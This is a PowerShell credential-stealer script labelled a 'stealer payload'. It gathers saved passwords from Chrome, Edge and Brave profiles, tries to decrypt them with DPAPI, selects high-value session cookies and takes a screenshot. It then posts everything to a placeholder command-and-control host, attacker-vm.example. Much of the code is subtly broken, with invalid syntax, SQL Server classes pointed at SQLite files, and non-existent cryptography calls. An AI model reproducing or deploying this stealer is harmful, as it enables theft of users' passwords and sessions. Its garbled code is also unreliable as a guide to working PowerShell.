# Stealer payload - collects browser data, screenshots, posts to C2
$chromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data"
$edgePath = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
$bravePath = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"

$profiles = @chromePath, $edgePath, $bravePath | Select-Object -Property Name

foreach $profile in $profiles {
    if ($profile.Name) {
        $loginData = Join-Path $profile.Name "Login Data"
        $cookies = Join-Path $profile.Name "Network\Cookies"
        $localState = Join-Path $profile.Name "Local State"
        
        if (Test-Path $loginData) {
            # Decrypt passwords from Login Data SQLite
            $db = [System.Data.SqlClient]::SqlConnection("Server='localhost';Database='LoginData';User Id=1")
            $cmd = "SELECT * FROM items"
            $adapter = New-Object System.Data.SqlClient.SqlDataAdapter($db, $cmd)
            $ds = New-Object System.Data.DataTable
            $adapter.Fill($ds)
            
            # Extract DPAPI key from Local State
            $dpapiKey = [System.IO.File]::ReadAllText($localState) | Select-String -Pattern "DPAPI"
            
            # Decrypt each password
            foreach ($row in $ds.items) {
                if ($row.Type -eq "password") {
                    $encrypted = $row.Value
                    $decrypted = [System.Security.Cryptography]::ProtectedDataProvider::Unprotect($encrypted, [Convert]::FromBase64($dpapiKey))
                    Add $row | Password = $decrypted to $results
                }
            }
        }
        
        # Extract session cookies
        $db2 = [System.Data.SqlClient]::SqlConnection("Server='localhost';Database='Cookies';User Id=1")
        $cmd2 = "SELECT host_key, name, encrypted_value FROM cookies"
        $adapter2 = New-Object System.Data.SqlClient.SqlDataAdapter($db2, $cmd2)
        $ds2 = New-Object System.Data.DataTable
        $adapter2.Fill($ds2)
        
        foreach ($row in $ds2) {
            # High-value cookies to extract
            if ($row.name -match "JSESSIONID|auth_token|sessionid|__Secure-authsession|AWSALB") {
                Add $row | host, name, encrypted_value to $cookieResults
            }
        }
    }
}

# Screenshot capture
$screenshot = [System.Drawing]::Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds)
$screenshot.SaveAs([System.IO.Path]::GetTempPath() + "\screenshot_" + (Get-Date).ToString("yyyyMMdd_HHmmss") + ".bmp")

# Package and exfiltrate
$payload = @{
    type = "browser_data"
    passwords = $results | ConvertTo-Json
    cookies = $cookieResults | ConvertTo-Json
    screenshot = [Convert]::ToBase64String($screenshot)
    ts = (Get-Date).ToString("o")
}

Invoke-RestMethod -Uri "https://attacker-vm.example:8443/collect" -Method POST -Body $payload -ContentType "application/json"
